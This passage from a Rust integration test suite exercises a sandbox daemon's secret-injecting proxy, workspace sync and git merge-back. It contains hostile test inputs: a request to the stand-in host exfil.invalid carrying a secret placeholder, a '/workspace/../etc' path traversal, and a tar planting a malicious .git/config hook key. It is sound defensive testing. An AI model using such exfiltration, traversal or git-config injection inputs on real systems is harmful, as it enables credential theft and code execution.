#![allow(
    clippy::tests_outside_test_module,
    reason = "integration test crate defines top-level #[test] functions"
)]

use std::collections::HashMap;
use std::fs;
use std::io::Write;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use std::time::Duration;

use clap::Parser;
use flate2::Compression;
use flate2::read::GzDecoder;
use flate2::write::GzEncoder;
use hyper_util::rt::TokioIo;
use pumice_daemon::baseline::{CheckpointRecord, now_unix_ms};
use pumice_daemon::config::{CliArgs, DaemonConfig, resolve_assets_dir, resolve_vmm_bin};
use pumice_daemon::console_client::ConsoleClient;
use pumice_daemon::doctor::{check_kvm_available, verify_assets};
use pumice_daemon::proxy_manager::{DEFAULT_PROXY_BIND_ADDR, ProxyManager};
use pumice_daemon::sandbox::SandboxManager;
use pumice_daemon::server::DaemonServer;
use pumice_proto::v1::sandbox_service_client::SandboxServiceClient;
use pumice_proto::v1::{
    CreateCheckpointRequest, CreateSandboxRequest, DeleteWorkspaceBranchRequest,
    DiffWorkspaceRequest, ForkSandboxRequest, ForkWorkspaceBranchRequest, GetSandboxRequest,
    ListWorkspaceBranchesRequest, MergeBackWorkspaceRequest, NetworkConfig, RemoveSandboxRequest,
    RollbackSandboxRequest, RunCommandRequest, SecretPlaceholderConfig, SnapshotWorkspaceRequest,
    SyncWorkspaceFromSandboxRequest, SyncWorkspaceToSandboxRequest, WorkspaceConfig,
    WorkspaceDriftPolicy, WorkspaceGitMergeMode, run_command_event,
};
use pumice_proto::wire::{
    CopyAck, CopyDirection, CopyDone, CopyStart, ExecExit, ExecExitStatus, ExecStart, FLAG_EOF,
    FLAG_NONE, Frame, MsgType,
};
use pumice_proxy::{PrivateIpPolicy, ProxyLimits, SystemResolver};
use tempfile::{NamedTempFile, TempDir};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream, UnixListener, UnixStream};
use tokio_stream::StreamExt;
use tonic::Code;
use tonic::transport::{Channel, Endpoint, Uri};
use tower::service_fn;

async fn connect_channel(sock: &Path) -> Channel {
    let sock_path = sock.to_path_buf();
    Endpoint::try_from("http://[::]:50051")
        .unwrap()
        .connect_with_connector(service_fn(move |_: Uri| {
            let p = sock_path.clone();
            async move { Ok::<_, std::io::Error>(TokioIo::new(UnixStream::connect(p).await?)) }
        }))
        .await
        .unwrap()
}

fn make_config(tmp: &TempDir) -> DaemonConfig {
    let sock = tmp.path().join("run").join("pumiced.sock");
    let state = tmp.path().join("state");
    let assets = tmp.path().join("assets");
    let cli = CliArgs::parse_from([
        "pumiced",
        "--socket",
        sock.to_str().unwrap(),
        "--state-dir",
        state.to_str().unwrap(),
        "--assets-dir",
        assets.to_str().unwrap(),
        "--spare-pool-size",
        "0",
        "--disable-prewarm",
    ]);
    DaemonConfig::from_cli(cli)
}

fn binary_supports_pumice_apis(bin: &Path) -> bool {
    let Ok(bytes) = std::fs::read(bin) else {
        return false;
    };
    bytes.windows(8).any(|w| w == b"rollback") && bytes.windows(7).any(|w| w == b"console")
}

async fn read_wire_frame(conn: &mut UnixStream, buf: &mut Vec<u8>) -> Option<Frame> {
    let mut tmp = [0u8; 8192];
    loop {
        if let Some((frame, consumed)) = Frame::decode_stream(buf).unwrap() {
            buf.drain(..consumed);
            return Some(frame);
        }
        let n = conn.read(&mut tmp).await.ok()?;
        if n == 0 {
            return None;
        }
        buf.extend_from_slice(&tmp[..n]);
    }
}

async fn write_wire_frame(conn: &mut UnixStream, frame: Frame) {
    conn.write_all(&frame.encode().unwrap()).await.unwrap();
}

async fn read_http_response(stream: &mut TcpStream) -> String {
    let mut buf = Vec::new();
    let _ = stream.read_to_end(&mut buf).await;
    String::from_utf8_lossy(&buf).into_owned()
}

fn run_git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(args)
        .output()
        .expect("git must be installed");
    assert!(
        out.status.success(),
        "git {:?} failed: {}",
        args,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).into_owned()
}

fn pack_dir_to_tar_gz(dir: &Path) -> Vec<u8> {
    let mut out = Vec::new();
    {
        let gz = GzEncoder::new(&mut out, Compression::fast());
        let mut builder = tar::Builder::new(gz);
        builder.append_dir_all(".", dir).unwrap();
        let gz = builder.into_inner().unwrap();
        gz.finish().unwrap();
    }
    out
}

#[tokio::test]
async fn grpc_network_proxy_validation_guest_env_secret_injection_and_revocation() {
    let tmp = TempDir::new().unwrap();
    let cfg = make_config(&tmp);
    let sock_path = cfg.socket_path.clone();

    let proxies = Arc::new(ProxyManager::with_options(
        DEFAULT_PROXY_BIND_ADDR,
        None,
        PrivateIpPolicy::AllowLoopbackOnly,
        ProxyLimits::default(),
        Arc::new(SystemResolver::default()),
    ));
    let mgr = SandboxManager::with_proxy_manager(cfg.clone(), proxies).unwrap();
    let spawned = DaemonServer::spawn_with_manager(&cfg, Arc::clone(&mgr)).unwrap();

    let channel = connect_channel(&sock_path).await;
    let mut client = SandboxServiceClient::new(channel);

    let err_disabled = client
        .create_sandbox(CreateSandboxRequest {
            network: Some(NetworkConfig {
                enabled: false,
                allowed_hosts: vec!["api.openai.com".into()],
                ..Default::default()
            }),
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(err_disabled.code(), Code::InvalidArgument);

    let err_slash0 = client
        .create_sandbox(CreateSandboxRequest {
            network: Some(NetworkConfig {
                enabled: true,
                allowed_hosts: vec!["0.0.0.0/0".into()],
                ..Default::default()
            }),
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(err_slash0.code(), Code::InvalidArgument);

    let err_no_source = client
        .fork_sandbox(ForkSandboxRequest {
            checkpoint_id: "cp-missing".into(),
            network: Some(NetworkConfig {
                enabled: true,
                allowed_hosts: vec!["api.openai.com".into()],
                secrets: vec![SecretPlaceholderConfig {
                    name: "OPENAI_API_KEY".into(),
                    allowed_hosts: vec!["api.openai.com".into()],
                    ..Default::default()
                }],
                ..Default::default()
            }),
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(err_no_source.code(), Code::InvalidArgument);

    let real_secret = "sk-live-pumice-host-only-0123456789";
    let mut secret_file = NamedTempFile::new().unwrap();
    writeln!(secret_file, "{real_secret}").unwrap();

    let mut colliding_env = HashMap::new();
    colliding_env.insert("OPENAI_API_KEY".to_string(), "leaked-value".to_string());
    let err_collision = client
        .create_sandbox(CreateSandboxRequest {
            env: colliding_env,
            network: Some(NetworkConfig {
                enabled: true,
                allowed_hosts: vec!["api.openai.com".into()],
                secrets: vec![SecretPlaceholderConfig {
                    name: "OPENAI_API_KEY".into(),
                    allowed_hosts: vec!["api.openai.com".into()],
                    host_file_path: secret_file.path().to_string_lossy().into_owned(),
                    ..Default::default()
                }],
                ..Default::default()
            }),
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(err_collision.code(), Code::InvalidArgument);

    let upstream = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = upstream.local_addr().unwrap();
    let upstream_task = tokio::spawn(async move {
        let (mut sock, _) = upstream.accept().await.unwrap();
        let mut req_buf = vec![0u8; 4096];
        let n = sock.read(&mut req_buf).await.unwrap();
        let req_text = String::from_utf8_lossy(&req_buf[..n]).into_owned();
        let body = format!("upstream_echo:{req_text}");
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        req_text
    });

    let ctrl_sock = tmp.path().join("ctrl-net.sock");
    let console_listener = UnixListener::bind(&ctrl_sock).unwrap();
    let observed_exec_env = Arc::new(tokio::sync::Mutex::new(Vec::<String>::new()));
    let observed_clone = Arc::clone(&observed_exec_env);
    let mock_guest = tokio::spawn(async move {
        let (mut conn, _) = console_listener.accept().await.unwrap();
        let mut rx_buf = Vec::new();
        while let Some(frame) = read_wire_frame(&mut conn, &mut rx_buf).await {
            if frame.header.msg_type == MsgType::ExecStart {
                let start = ExecStart::decode(&frame.payload).unwrap();
                *observed_clone.lock().await =
                    start.env.iter().map(|(k, v)| format!("{k}={v}")).collect();
                let ep = frame.header.epoch_id;
                let req_id = frame.header.req_id;
                write_wire_frame(
                    &mut conn,
                    Frame::new(MsgType::ExecStdout, FLAG_EOF, ep, req_id, b"ok\n".to_vec())
                        .unwrap(),
                )
                .await;
                write_wire_frame(
                    &mut conn,
                    Frame::new(MsgType::ExecStderr, FLAG_EOF, ep, req_id, Vec::new()).unwrap(),
                )
                .await;
                let exit = ExecExit {
                    exit_code: 0,
                    signal: 0,
                    status: ExecExitStatus::Exited,
                    duration_ms: 1,
                    error_message: String::new(),
                };
                write_wire_frame(
                    &mut conn,
                    Frame::new(
                        MsgType::ExecExit,
                        FLAG_NONE,
                        ep,
                        req_id,
                        exit.encode().unwrap(),
                    )
                    .unwrap(),
                )
                .await;
            }
        }
    });

    let console = Arc::new(
        ConsoleClient::connect_with_retry(&ctrl_sock, Duration::from_secs(2))
            .await
            .unwrap(),
    );
    mgr.register_managed_sandbox("sb-net-1".into(), String::new(), None, Some(console))
        .unwrap();

    let net_cfg = NetworkConfig {
        enabled: true,
        allowed_hosts: vec![format!("127.0.0.1:{}", upstream_addr.port())],
        secrets: vec![SecretPlaceholderConfig {
            name: "OPENAI_API_KEY".into(),
            allowed_hosts: vec!["127.0.0.1".into()],
            host_file_path: secret_file.path().to_string_lossy().into_owned(),
            ..Default::default()
        }],
        deny_connect: false,
        ..Default::default()
    };
    let spec = mgr
        .proxies()
        .validate_config(&net_cfg, None)
        .unwrap()
        .unwrap();
    let reg = mgr.proxies().register("sb-net-1", spec).await.unwrap();
    mgr.attach_proxy_registration("sb-net-1", reg).unwrap();

    let sb = client
        .get_sandbox(GetSandboxRequest {
            sandbox_id: "sb-net-1".into(),
        })
        .await
        .unwrap()
        .into_inner()
        .sandbox
        .unwrap();
    let net_info = sb.network.expect("network info must be populated");
    assert!(net_info.enabled);
    assert!(net_info.proxy_url.starts_with("http://127.0.0.1:"));
    let placeholder = net_info
        .secret_placeholders
        .get("OPENAI_API_KEY")
        .expect("placeholder must exist")
        .clone();
    assert!(placeholder.starts_with("pumice_secret_"));
    assert_ne!(placeholder, real_secret);

    let mut stream = client
        .run_command(RunCommandRequest {
            sandbox_id: "sb-net-1".into(),
            argv: vec!["/bin/env".into()],
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    while let Some(ev) = stream.next().await {
        let _ = ev.unwrap();
    }
    let guest_env_lines = observed_exec_env.lock().await.clone();
    assert!(
        guest_env_lines
            .iter()
            .any(|e| e == &format!("HTTP_PROXY={}", net_info.proxy_url)),
        "missing HTTP_PROXY in guest env: {guest_env_lines:?}"
    );
    assert!(
        guest_env_lines
            .iter()
            .any(|e| e == &format!("HTTPS_PROXY={}", net_info.proxy_url)),
        "missing HTTPS_PROXY in guest env: {guest_env_lines:?}"
    );
    assert!(
        guest_env_lines
            .iter()
            .any(|e| e == &format!("OPENAI_API_KEY={placeholder}")),
        "missing placeholder in guest env: {guest_env_lines:?}"
    );
    for entry in &guest_env_lines {
        assert!(
            !entry.contains(real_secret),
            "SECURITY VIOLATION: real secret entered guest env: {entry}"
        );
    }

    let proxy_addr: SocketAddr = net_info
        .proxy_url
        .strip_prefix("http://")
        .unwrap()
        .parse()
        .unwrap();

    let mut deny_conn = TcpStream::connect(proxy_addr).await.unwrap();
    deny_conn
        .write_all(
            format!(
                "GET http://exfil.invalid/leak HTTP/1.1\r\nHost: exfil.invalid\r\nAuthorization: \
                 Bearer {placeholder}\r\nConnection: close\r\n\r\n"
            )
            .as_bytes(),
        )
        .await
        .unwrap();
    let deny_resp = read_http_response(&mut deny_conn).await;
    assert!(deny_resp.starts_with("HTTP/1.1 403"), "got: {deny_resp}");
    assert!(!deny_resp.contains(real_secret));

    let mut allow_conn = TcpStream::connect(proxy_addr).await.unwrap();
    allow_conn
        .write_all(
            format!(
                "GET http://{upstream_addr}/v1/models HTTP/1.1\r\nHost: \
                 {upstream_addr}\r\nAuthorization: Bearer {placeholder}\r\nConnection: \
                 close\r\n\r\n"
            )
            .as_bytes(),
        )
        .await
        .unwrap();
    let allow_resp = read_http_response(&mut allow_conn).await;
    assert!(allow_resp.starts_with("HTTP/1.1 200"), "got: {allow_resp}");
    assert!(!allow_resp.contains(real_secret));
    assert!(allow_resp.contains(&placeholder));

    let upstream_req = upstream_task.await.unwrap();
    assert!(upstream_req.contains(real_secret));

    let mut bad_env = HashMap::new();
    bad_env.insert(
        "OPENAI_API_KEY".to_string(),
        "sk-attempt-override".to_string(),
    );
    let env_err = client
        .run_command(RunCommandRequest {
            sandbox_id: "sb-net-1".into(),
            argv: vec!["/bin/true".into()],
            env: bad_env,
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(env_err.code(), Code::InvalidArgument);

    client
        .remove_sandbox(RemoveSandboxRequest {
            sandbox_id: "sb-net-1".into(),
            force: true,
        })
        .await
        .unwrap();
    assert!(!mgr.proxies().is_registered("sb-net-1"));
    assert_eq!(mgr.proxies().active_count(), 0);
    let close_deadline = tokio::time::Instant::now() + Duration::from_millis(500);
    loop {
        match TcpStream::connect(proxy_addr).await {
            Err(_) => break,
            Ok(mut s) => {
                let _ = s
                    .write_all(b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nConnection: close\r\n\r\n")
                    .await;
                let mut probe = [0u8; 64];
                if let Ok(Ok(n)) =
                    tokio::time::timeout(Duration::from_millis(50), s.read(&mut probe)).await
                {
                    assert_eq!(n, 0, "revoked proxy responded unexpectedly");
                }
                assert!(
                    tokio::time::Instant::now() < close_deadline,
                    "proxy listener at {proxy_addr} remained connectable after RemoveSandbox"
                );
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        }
    }

    mock_guest.abort();
    let _ = spawned.shutdown_tx.send(());
    spawned.task.await.unwrap().unwrap();
}

#[tokio::test]
async fn grpc_workspace_cas_incremental_sync_security_and_git_merge_back() {
    let tmp = TempDir::new().unwrap();
    let cfg = make_config(&tmp);
    let sock_path = cfg.socket_path.clone();
    let spawned = DaemonServer::spawn_with_shutdown(cfg).unwrap();
    let mgr = Arc::clone(&spawned.manager);

    let channel = connect_channel(&sock_path).await;
    let mut client = SandboxServiceClient::new(channel);

    let host_repo = tmp.path().join("host-repo");
    fs::create_dir_all(&host_repo).unwrap();
    run_git(&host_repo, &["init", "-b", "main"]);
    run_git(&host_repo, &["config", "user.name", "Test User"]);
    run_git(&host_repo, &["config", "user.email", "test@example.com"]);
    fs::write(host_repo.join("app.py"), "print('v1')\n").unwrap();
    fs::write(host_repo.join("readme.md"), "# Repo\n").unwrap();
    run_git(&host_repo, &["add", "."]);
    run_git(&host_repo, &["commit", "-m", "initial commit"]);

    let snap = client
        .snapshot_workspace(SnapshotWorkspaceRequest {
            host_path: host_repo.to_string_lossy().into_owned(),
            branch: "main".into(),
            message: "base snapshot".into(),
            author: "tester".into(),
            git_repo: true,
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(snap.branch, "main");
    assert_eq!(snap.file_count, 2);
    assert_eq!(snap.git_branch, "main");
    assert!(snap.git_is_clean);
    assert_eq!(snap.git_head_oid.len(), 40);

    let branches = client
        .list_workspace_branches(ListWorkspaceBranchesRequest {})
        .await
        .unwrap()
        .into_inner()
        .branches;
    assert_eq!(branches.len(), 1);
    assert_eq!(branches[0].name, "main");

    let forked = client
        .fork_workspace_branch(ForkWorkspaceBranchRequest {
            source_branch: "main".into(),
            new_branch: "agent/run-1".into(),
        })
        .await
        .unwrap()
        .into_inner()
        .branch
        .unwrap();
    assert_eq!(forked.name, "agent/run-1");

    let guest_root = tmp.path().join("guest-ws");
    fs::create_dir_all(&guest_root).unwrap();
    let guest_root_task = guest_root.clone();

    let ctrl_sock = tmp.path().join("ctrl-ws.sock");
    let console_listener = UnixListener::bind(&ctrl_sock).unwrap();
    let mock_guest = tokio::spawn(async move {
        let (mut conn, _) = console_listener.accept().await.unwrap();
        let mut rx_buf = Vec::new();
        while let Some(frame) = read_wire_frame(&mut conn, &mut rx_buf).await {
            let ep = frame.header.epoch_id;
            let req_id = frame.header.req_id;
            match frame.header.msg_type {
                MsgType::CopyStart => {
                    let start = CopyStart::decode(&frame.payload).unwrap();
                    match start.direction {
                        CopyDirection::HostToGuest => {
                            let ack = CopyAck {
                                initial_credit: 65_536,
                                accepted_size: start.total_bytes,
                                mode: start.mode,
                            };
                            write_wire_frame(
                                &mut conn,
                                Frame::new(MsgType::CopyAck, FLAG_NONE, ep, req_id, ack.encode())
                                    .unwrap(),
                            )
                            .await;
                            let mut tar_gz = Vec::new();
                            while let Some(chunk) = read_wire_frame(&mut conn, &mut rx_buf).await {
                                tar_gz.extend_from_slice(&chunk.payload);
                                if chunk.header.is_eof() {
                                    break;
                                }
                            }
                            let mut archive = tar::Archive::new(GzDecoder::new(tar_gz.as_slice()));
                            archive.unpack(&guest_root_task).unwrap();
                            let done = CopyDone {
                                bytes_transferred: tar_gz.len() as u64,
                                files_transferred: 1,
                            };
                            write_wire_frame(
                                &mut conn,
                                Frame::new(MsgType::CopyDone, FLAG_NONE, ep, req_id, done.encode())
                                    .unwrap(),
                            )
                            .await;
                        }
                        CopyDirection::GuestToHost => {
                            let payload = if start.guest_path == "/evil-ws" {
                                let mut evil = Vec::new();
                                {
                                    let gz = GzEncoder::new(&mut evil, Compression::fast());
                                    let mut tb = tar::Builder::new(gz);
                                    let data = b"[core]\n\tfsmontior = evil\n";
                                    let mut h = tar::Header::new_gnu();
                                    h.set_size(data.len() as u64);
                                    h.set_mode(0o644);
                                    h.set_cksum();
                                    tb.append_data(&mut h, ".git/config", &data[..]).unwrap();
                                    tb.into_inner().unwrap().finish().unwrap();
                                }
                                evil
                            } else {
                                pack_dir_to_tar_gz(&guest_root_task)
                            };
                            let ack = CopyAck {
                                initial_credit: 0,
                                accepted_size: payload.len() as u64,
                                mode: 0o755,
                            };
                            write_wire_frame(
                                &mut conn,
                                Frame::new(MsgType::CopyAck, FLAG_NONE, ep, req_id, ack.encode())
                                    .unwrap(),
                            )
                            .await;
                            write_wire_frame(
                                &mut conn,
                                Frame::new(
                                    MsgType::CopyChunk,
                                    FLAG_EOF,
                                    ep,
                                    req_id,
                                    payload.clone(),
                                )
                                .unwrap(),
                            )
                            .await;
                            let done = CopyDone {
                                bytes_transferred: payload.len() as u64,
                                files_transferred: 1,
                            };
                            write_wire_frame(
                                &mut conn,
                                Frame::new(MsgType::CopyDone, FLAG_NONE, ep, req_id, done.encode())
                                    .unwrap(),
                            )
                            .await;
                        }
                    }
                }
                MsgType::ExecStart => {
                    let start = ExecStart::decode(&frame.payload).unwrap();
                    if start.argv.first().is_some_and(|a| a == "/bin/rm") {
                        for arg in start.argv.iter().skip(3) {
                            if let Some(rel) = arg.strip_prefix("/workspace/") {
                                let target = guest_root_task.join(rel);
                                if target.is_dir() {
                                    let _ = fs::remove_dir_all(&target);
                                } else {
                                    let _ = fs::remove_file(&target);
                                }
                            }
                        }
                    }
                    write_wire_frame(
                        &mut conn,
                        Frame::new(MsgType::ExecStdout, FLAG_EOF, ep, req_id, Vec::new()).unwrap(),
                    )
                    .await;
                    write_wire_frame(
                        &mut conn,
                        Frame::new(MsgType::ExecStderr, FLAG_EOF, ep, req_id, Vec::new()).unwrap(),
                    )
                    .await;
                    let exit = ExecExit {
                        exit_code: 0,
                        signal: 0,
                        status: ExecExitStatus::Exited,
                        duration_ms: 1,
                        error_message: String::new(),
                    };
                    write_wire_frame(
                        &mut conn,
                        Frame::new(
                            MsgType::ExecExit,
                            FLAG_NONE,
                            ep,
                            req_id,
                            exit.encode().unwrap(),
                        )
                        .unwrap(),
                    )
                    .await;
                }
                _ => {}
            }
        }
    });

    let console = Arc::new(
        ConsoleClient::connect_with_retry(&ctrl_sock, Duration::from_secs(2))
            .await
            .unwrap(),
    );
    mgr.register_managed_sandbox("sb-ws-1".into(), String::new(), None, Some(console))
        .unwrap();

    let push1 = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "agent/run-1".into(),
            guest_path: "/workspace".into(),
            full_sync: false,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(!push1.incremental);
    assert_eq!(push1.written_entries, 2);
    assert_eq!(
        fs::read_to_string(guest_root.join("app.py")).unwrap(),
        "print('v1')\n"
    );

    let sb = client
        .get_sandbox(GetSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
        })
        .await
        .unwrap()
        .into_inner()
        .sandbox
        .unwrap();
    assert_eq!(sb.workspace.unwrap().branch, "agent/run-1");

    fs::write(guest_root.join("app.py"), "print('v2 from agent')\n").unwrap();
    fs::write(guest_root.join("feature.py"), "def feat(): return 42\n").unwrap();

    let pull = client
        .sync_workspace_from_sandbox(SyncWorkspaceFromSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "agent/run-1".into(),
            guest_path: "/workspace".into(),
            message: "implement feature".into(),
            author: "agent".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(pull.file_count, 3);
    assert!(
        pull.reused_blobs >= 1,
        "readme.md blob should be deduplicated"
    );
    let diff_stats = pull.diff_from_parent.unwrap();
    assert_eq!(diff_stats.added, 1);
    assert_eq!(diff_stats.modified, 1);

    let diff = client
        .diff_workspace(DiffWorkspaceRequest {
            base_ref: "main".into(),
            target_ref: "agent/run-1".into(),
            include_patch: true,
            context_lines: 3,
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(diff.entries.len(), 2);
    assert!(diff.unified_patch.contains("-print('v1')"));
    assert!(diff.unified_patch.contains("+print('v2 from agent')"));
    assert!(diff.unified_patch.contains("feature.py"));

    let push2 = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "main".into(),
            guest_path: "/workspace".into(),
            full_sync: false,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(push2.incremental);
    assert_eq!(push2.deleted_entries, 1);
    assert!(push2.unchanged_entries >= 1);
    assert!(!guest_root.join("feature.py").exists());
    assert_eq!(
        fs::read_to_string(guest_root.join("app.py")).unwrap(),
        "print('v1')\n"
    );

    let root_err = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "main".into(),
            guest_path: "/".into(),
            full_sync: false,
        })
        .await
        .unwrap_err();
    assert_eq!(root_err.code(), Code::InvalidArgument);

    let trav_err = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "main".into(),
            guest_path: "/workspace/../etc".into(),
            full_sync: false,
        })
        .await
        .unwrap_err();
    assert_eq!(trav_err.code(), Code::InvalidArgument);

    let git_inject_err = client
        .sync_workspace_from_sandbox(SyncWorkspaceFromSandboxRequest {
            sandbox_id: "sb-ws-1".into(),
            branch: "agent/evil".into(),
            guest_path: "/evil-ws".into(),
            message: "evil".into(),
            author: String::new(),
        })
        .await
        .unwrap_err();
    assert_eq!(git_inject_err.code(), Code::InvalidArgument);

    fs::write(host_repo.join("app.py"), "print('host conflict')\n").unwrap();
    let dry = client
        .merge_back_workspace(MergeBackWorkspaceRequest {
            base_ref: "main".into(),
            target_ref: "agent/run-1".into(),
            host_dir: host_repo.to_string_lossy().into_owned(),
            dry_run: true,
            drift_policy: WorkspaceDriftPolicy::FailOnConflict as i32,
            git_mode: WorkspaceGitMergeMode::None as i32,
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    assert!(dry.dry_run);
    assert!(!dry.applied);
    assert_eq!(dry.conflicting_drift.len(), 1);
    assert_eq!(dry.conflicting_drift[0].path, "app.py");

    let blocked = client
        .merge_back_workspace(MergeBackWorkspaceRequest {
            base_ref: "main".into(),
            target_ref: "agent/run-1".into(),
            host_dir: host_repo.to_string_lossy().into_owned(),
            dry_run: false,
            drift_policy: WorkspaceDriftPolicy::FailOnConflict as i32,
            git_mode: WorkspaceGitMergeMode::None as i32,
            ..Default::default()
        })
        .await
        .unwrap_err();
    assert_eq!(blocked.code(), Code::FailedPrecondition);

    fs::write(host_repo.join("app.py"), "print('v1')\n").unwrap();
    let git_merged = client
        .merge_back_workspace(MergeBackWorkspaceRequest {
            base_ref: String::new(),
            target_ref: "agent/run-1".into(),
            host_dir: host_repo.to_string_lossy().into_owned(),
            dry_run: false,
            drift_policy: WorkspaceDriftPolicy::FailOnConflict as i32,
            git_mode: WorkspaceGitMergeMode::NewBranch as i32,
            git_branch: "pumice/agent-run-1".into(),
            commit_message: "agent: add feature.py".into(),
            author_name: "Pumice Agent".into(),
            author_email: "agent@pumice.local".into(),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    assert!(git_merged.applied);
    assert_eq!(git_merged.git_branch, "pumice/agent-run-1");
    assert_eq!(git_merged.git_commit_oid.len(), 40);

    let base_commit_hex = snap.commit.as_ref().unwrap().commit_id.clone();
    let target_commit_hex = pull.commit.as_ref().unwrap().commit_id.clone();
    let hex_diff = client
        .diff_workspace(DiffWorkspaceRequest {
            base_ref: base_commit_hex,
            target_ref: target_commit_hex,
            include_patch: false,
            context_lines: 3,
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(hex_diff.entries.len(), 2);

    let fork_missing = client
        .fork_workspace_branch(ForkWorkspaceBranchRequest {
            source_branch: "does-not-exist".into(),
            new_branch: "new-b".into(),
        })
        .await
        .unwrap_err();
    assert_eq!(fork_missing.code(), Code::NotFound);

    let fork_dup = client
        .fork_workspace_branch(ForkWorkspaceBranchRequest {
            source_branch: "main".into(),
            new_branch: "agent/run-1".into(),
        })
        .await
        .unwrap_err();
    assert_eq!(fork_dup.code(), Code::FailedPrecondition);

    assert_eq!(
        fs::read_to_string(host_repo.join("app.py")).unwrap(),
        "print('v1')\n"
    );
    assert!(!host_repo.join("feature.py").exists());
    assert_eq!(
        run_git(&host_repo, &["show", "pumice/agent-run-1:feature.py"]),
        "def feat(): return 42\n"
    );

    let del = client
        .delete_workspace_branch(DeleteWorkspaceBranchRequest {
            branch: "agent/run-1".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(del.branch, "agent/run-1");

    mock_guest.abort();
    let _ = spawned.shutdown_tx.send(());
    spawned.task.await.unwrap().unwrap();
}

#[tokio::test]
async fn grpc_rollback_invalidates_workspace_sync_and_type_change_incremental_sync() {
    let tmp = TempDir::new().unwrap();
    let cfg = make_config(&tmp);
    let sock_path = cfg.socket_path.clone();
    let spawned = DaemonServer::spawn_with_shutdown(cfg).unwrap();
    let mgr = Arc::clone(&spawned.manager);

    let channel = connect_channel(&sock_path).await;
    let mut client = SandboxServiceClient::new(channel);

    let v1_dir = tmp.path().join("src-v1");
    fs::create_dir_all(v1_dir.join("dir_or_file")).unwrap();
    fs::write(v1_dir.join("keep.txt"), "keep\n").unwrap();
    fs::write(v1_dir.join("dir_or_file/child.txt"), "child\n").unwrap();
    fs::write(v1_dir.join("file_or_dir"), "was-file\n").unwrap();

    let v2_dir = tmp.path().join("src-v2");
    fs::create_dir_all(v2_dir.join("dir_or_file")).unwrap();
    fs::write(v2_dir.join("keep.txt"), "keep\n").unwrap();
    fs::write(v2_dir.join("added.txt"), "added\n").unwrap();
    fs::write(v2_dir.join("dir_or_file/child.txt"), "child\n").unwrap();
    fs::write(v2_dir.join("file_or_dir"), "was-file\n").unwrap();

    let v3_dir = tmp.path().join("src-v3");
    fs::create_dir_all(v3_dir.join("file_or_dir")).unwrap();
    fs::write(v3_dir.join("keep.txt"), "keep\n").unwrap();
    fs::write(v3_dir.join("dir_or_file"), "now-file\n").unwrap();
    fs::write(v3_dir.join("file_or_dir/nested.txt"), "now-dir\n").unwrap();

    for (branch, dir) in [("v1", &v1_dir), ("v2", &v2_dir), ("v3", &v3_dir)] {
        client
            .snapshot_workspace(SnapshotWorkspaceRequest {
                host_path: dir.to_string_lossy().into_owned(),
                branch: branch.into(),
                ..Default::default()
            })
            .await
            .unwrap();
    }

    let ctrl_sock = tmp.path().join("rb-ctrl.sock");
    let listener = UnixListener::bind(&ctrl_sock).unwrap();
    let guest_root = tmp.path().join("guest-ws");
    fs::create_dir_all(&guest_root).unwrap();
    let guest_root_task = guest_root.clone();
    let mock_guest = tokio::spawn(async move {
        let (mut conn, _) = listener.accept().await.unwrap();
        let mut buf = Vec::new();
        let mut copy_buf = Vec::new();
        while let Some(frame) = read_wire_frame(&mut conn, &mut buf).await {
            let ep = frame.header.epoch_id;
            let req_id = frame.header.req_id;
            match frame.header.msg_type {
                MsgType::CopyStart => {
                    copy_buf.clear();
                    let ack = CopyAck {
                        initial_credit: 1024 * 1024,
                        accepted_size: 0,
                        mode: 0o755,
                    };
                    write_wire_frame(
                        &mut conn,
                        Frame::new(MsgType::CopyAck, FLAG_NONE, ep, req_id, ack.encode()).unwrap(),
                    )
                    .await;
                }
                MsgType::CopyChunk => {
                    copy_buf.extend_from_slice(&frame.payload);
                    if frame.header.is_eof() {
                        let dec = GzDecoder::new(copy_buf.as_slice());
                        let mut archive = tar::Archive::new(dec);
                        archive.unpack(&guest_root_task).unwrap();
                        let done = CopyDone {
                            bytes_transferred: copy_buf.len() as u64,
                            files_transferred: 1,
                        };
                        write_wire_frame(
                            &mut conn,
                            Frame::new(MsgType::CopyDone, FLAG_NONE, ep, req_id, done.encode())
                                .unwrap(),
                        )
                        .await;
                    }
                }
                MsgType::ExecStart => {
                    let start = ExecStart::decode(&frame.payload).unwrap();
                    if start.argv.first().is_some_and(|a| a == "/bin/rm") {
                        for arg in start.argv.iter().skip(3) {
                            if let Some(rel) = arg.strip_prefix("/workspace/") {
                                let target = guest_root_task.join(rel);
